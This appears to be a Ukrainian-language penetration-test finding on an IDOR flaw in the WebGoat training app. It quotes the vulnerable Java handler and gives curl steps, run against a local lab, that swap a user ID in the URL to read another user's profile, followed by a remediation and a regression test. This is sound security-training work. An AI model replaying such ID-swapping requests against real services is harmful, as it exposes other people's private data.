# F1 – Горизонтальний обхід авторизації (перегляд чужого профілю, IDOR)

| Параметр | Значення |
|----------|----------|
| Маршрут | `GET /WebGoat/IDOR/profile/{userId}` |
| Клас цілі | `org.owasp.webgoat.lessons.idor.IDORViewOtherProfile` |
| CWE | **CWE-639** Authorization Bypass Through User-Controlled Key |
| OWASP | A01:2021 Broken Access Control |
| CVSS 3.1 | `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` = **6.5 (Medium)** |
| STRIDE | Information Disclosure / Elevation of Privilege |

## Суть вразливості

Метод-обробник приймає ідентифікатор профілю **зі шляху URL** і повертає профіль, не
перевіряючи, що запитуваний `userId` належить автентифікованому користувачу. Коментар у
самому коді цілі визнає відсутність горизонтальної перевірки:

```java
// secure code would ensure there was a horizontal access control check prior to
// dishing up the requested profile
UserProfile requestedProfile = new UserProfile(userId);
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
    return success(this)...
```

Автентифікований як `tom` користувач змінює `userId` у шляху і отримує чужий профіль
(`2342388`).

## Відтворення (на власному стенді 127.0.0.1)

```bash
# 0. автентифікуватися в уроці IDOR (tom/cat) – отримати cookie сесії
curl -s -c jar.txt -d "username=tom&password=cat" \
     http://127.0.0.1:8080/WebGoat/IDOR/login

# 1. переглянути ВЛАСНИЙ профіль (легітимно)
curl -s -b jar.txt http://127.0.0.1:8080/WebGoat/IDOR/profile

# 2. АТАКА: підставити чужий userId у шлях
curl -s -b jar.txt http://127.0.0.1:8080/WebGoat/IDOR/profile/2342388
#    ← у відповіді повертається профіль іншого користувача (role, color, userId)
```

**Ознака успіху:** тіло відповіді містить поля чужого профілю (`"userId":"2342388"`,
`role`, `color`), хоча запит зроблено від імені `tom`.

## Докази

> 🖼️ **Слот Д1 (знімок екрана).** Вставте сюди знімок із видимою curl-командою кроку 2 та
> відповіддю сервера з чужим профілем. Файл: `evidence/F1/F1-view-other-profile.png`.

## Усунення

Запровадити **серверну горизонтальну перевірку**: ідентифікатор ресурсу брати з контексту
сесії (принципала), а не з URL; якщо `{userId}` не збігається з принципалом і користувач не
має відповідної ролі – повертати `403 Forbidden`. Див. `fixes/0001-idor-horizontal-ac.patch`
та еталон `fixes/secure-reference/SecureProfileController.java`.

**Регресійний тест:** `tests/java/IDORViewProfileRegressionTest.java` – перевіряє, що запит
чужого `userId` повертає `403`, а власного – `200`.
